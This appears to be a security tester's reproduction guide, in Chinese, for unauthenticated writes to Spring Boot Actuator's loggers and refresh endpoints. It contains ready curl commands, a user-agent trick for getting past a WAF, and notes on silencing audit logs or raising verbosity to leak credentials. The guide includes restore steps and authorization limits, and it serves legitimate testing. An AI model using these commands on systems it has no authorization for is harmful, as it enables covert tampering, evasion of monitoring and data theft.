# Spring Boot Actuator /actuator/loggers 未授权写入（生产运行时日志级别）

## 结论
Actuator 管理面不只可读，`loggers` 还是**可写**的：无需 Cookie / Authorization / CSRF token，
`POST /<service>/actuator/loggers/{name}` + `{"configuredLevel":"TRACE|DEBUG|INFO|WARN|ERROR|OFF"}` 即 204，
并且能被回读证实运行时级别真的变了（`configuredLevel` 与 `effectiveLevel` 同步变化），
传 `null` 可复原。`POST /<service>/actuator/refresh` 同样匿名可调（200 + 变更键数组）。
同一管理面上 `env` 严格只读（POST 405）、`shutdown/restart` 未暴露（404 NO_HANDLER_FOUND）。

## 前置条件
- Spring Boot 应用公网可达，actuator 挂在 context-path 下，形如 `/<service>/actuator`。
- `/actuator` 索引的 `_links` 里出现 `loggers`（写能力的前提）与 `refresh`。
- 前置 CDN/WAF（Akamai 等）只做 UA ACL 时，必须带移动端 UA：`-A 'okhttp/4.12.0'`，浏览器 UA 常 403。
- 零账号、零 Cookie、零 Authorization；本机挂代理时必须 `--noproxy '*'`（否则代理伪页 200/204 是第一误判源）。
- **写操作纪律**：先记录原值，用不存在的探针 logger 证明能力，做完立刻复原并回读确认。不要直接对业务/审计 logger 长期改级别。

## 复现步骤

### 0) 定界：索引里有没有 loggers / refresh
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -i \
  https://<HOST>/<SERVICE>/actuator
```
判据：`200` + HAL `_links`，含 `loggers`、`refresh`；本例不含 `shutdown` / `restart`。
只有 `health`/`info` 就别往下走。

### 1) 取基线（复原依据）
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' \
  https://<HOST>/<SERVICE>/actuator/loggers/ROOT
curl -sk --noproxy '*' -A 'okhttp/4.12.0' \
  https://<HOST>/<SERVICE>/actuator/loggers/<TARGET_LOGGER>
```
记录 `configuredLevel`（可能为 null，表示继承父级）与 `effectiveLevel`。

### 2) 用不存在的探针 logger 写（零业务副作用）
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' \
  -X POST -H 'Content-Type: application/json' \
  -d '{"configuredLevel":"DEBUG"}' \
  -w '\n%{http_code}\n' \
  https://<HOST>/<SERVICE>/actuator/loggers/probe.artex.test
```
判据：`204` 空体。若 `401/403` 说明有鉴权；`405` 说明该端点被限制为只读。

### 3) 回读证明真的生效（204 本身不算证据）
```bash
for i in 1 2 3 4 5 6; do
  curl -sk --noproxy '*' -A 'okhttp/4.12.0' -w ' [%{http_code}]\n' \
    https://<HOST>/<SERVICE>/actuator/loggers/probe.artex.test
done
```
判据：任意一次命中 `200 {"configuredLevel":"DEBUG","effectiveLevel":"DEBUG"}` 即成立。
其余为 `404` 属多实例部署的正常现象——请求被负载均衡打到没注册该 logger 的实例。
**回读命中率低不代表写入失败**，多打几次或换实例即可；反过来，只看到 204 而从未回读成功，不能下结论。

### 4) 复原
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' \
  -X POST -H 'Content-Type: application/json' \
  -d '{"configuredLevel":null}' \
  -w '\n%{http_code}\n' \
  https://<HOST>/<SERVICE>/actuator/loggers/probe.artex.test
```
判据：`204`；随后回读只剩 `{"effectiveLevel":"..."}`（继承值），无 DEBUG 残留。
业务 logger 若确需临时上调，**按第 1 步记录的原值写回**，不要用 null 代替原值。

### 5) refresh（匿名可触发，谨慎）
```bash
curl -sk --noproxy '*' -A 'okhttp/4.12.0' -X POST -w '\n%{http_code}\n' \
  https://<HOST>/<SERVICE>/actuator/refresh
```
判据：`200` + 变更键名 JSON 数组。空数组 `[]` 表示当前没有可刷新的配置源（本例 env 只读，
没有外部配置注入点），**不产生运行期影响**；非空数组则代表真实重载，需要按返回键逐个评估。

### 6) 写能力边界（一次探完，避免把"部分可写"说成"全可写"）
| 端点 | 观测 | 含义 |
|---|---|---|
| `POST /actuator/env` | `405 {"errorCode":9009,"title":"Method not allowed","details":"Supported methods: GET"}` | env 只读（Spring Boot 2.x 起默认），不可覆盖配置 |
| `GET /actuator/shutdown` `/restart` | `404 {"errorCode":9008,"title":"NO_HANDLER_FOUND"}` | 未暴露，排除破坏性端点（不执行任何 POST） |
| `DELETE /actuator/caches` | `501` + CDN 边缘页 "Unsupported Request" | 被边缘方法白名单拦，且 `cacheManagers` 常为空 |
| `POST /actuator/loggers/{name}` | `204` + 回读生效 | **确认可写** |
| `POST /actuator/refresh` | `200 []` | 端点可调（有无实际影响看数组） |

## 影响
- 可**开**：把业务/HTTP 客户端/安全包调到 TRACE/DEBUG，让生产日志输出参数、报文头、SQL；
  配合日志外泄面（日志平台、S3 桶、错误页）可升级为凭据/令牌/PII 泄露。
- 可**关**：把审计/安全/告警包调成 `OFF`，压制取证与告警日志——真实对抗价值高于读取。
- 可对**任意新 logger 名**建条目（无白名单校验），说明写入路径没有任何业务约束。
- 与同主机其它暴露（`heapdump`/`env` 匿名读、Togglz 控制台匿名写）叠加时，该服务的整块生产管理面
  处于无鉴权且部分可写状态，应按"已失守"定级而非单点 medium。

## 失败 / 误判排查
| 现象 | 原因与处置 |
|---|---|
| `403` + 边缘错误页 | UA ACL：换 `-A 'okhttp/4.12.0'` 或目标 App 的 UA，降频 |
| `/actuator` 404 | context-path 猜错：从前端 bundle、`/v3/api-docs`、同域其他服务前缀找 |
| `POST` 返回 `405` 且含 `Supported methods: GET` | 该端点只读，别硬判；改造 `loggers` 或 `refresh` 测 |
| 写 `204` 但回读始终 404 | ① 多实例未捞到同实例 → 多打几次；② 边缘缓存 GET → 加随机 query；③ logger 名被后端拒绝 → 换纯小写包名 |
| 返回"成功"但 body 是 HTML/代理页 | 本机代理在作怪：`--noproxy '*'` / requests `trust_env=False` |
| `refresh` 返回非空数组 | 已触发真实重载，立刻评估并回退，不要连续触发 |
| 想复原却发现 `configuredLevel` 只可置 null | 原值若非 null，必须按第 1 步记录的值写回，不能图省事置 null |

## 边界（红线）
- 所有写操作先记录原值、用探针 logger 验证能力、同轮复原并回读确认；不得长期修改生产日志级别。
- 不碰 `shutdown` / `restart`；`caches` 的 DELETE 仅做一次只读式探测即可，不追打。
- 借日志升级到凭据前需单独授权，落盘的日志/凭据按敏感数据处理，用完删除。
- 第三方供应商环境只打其暴露的那个接口，不扩散到对方整个组织。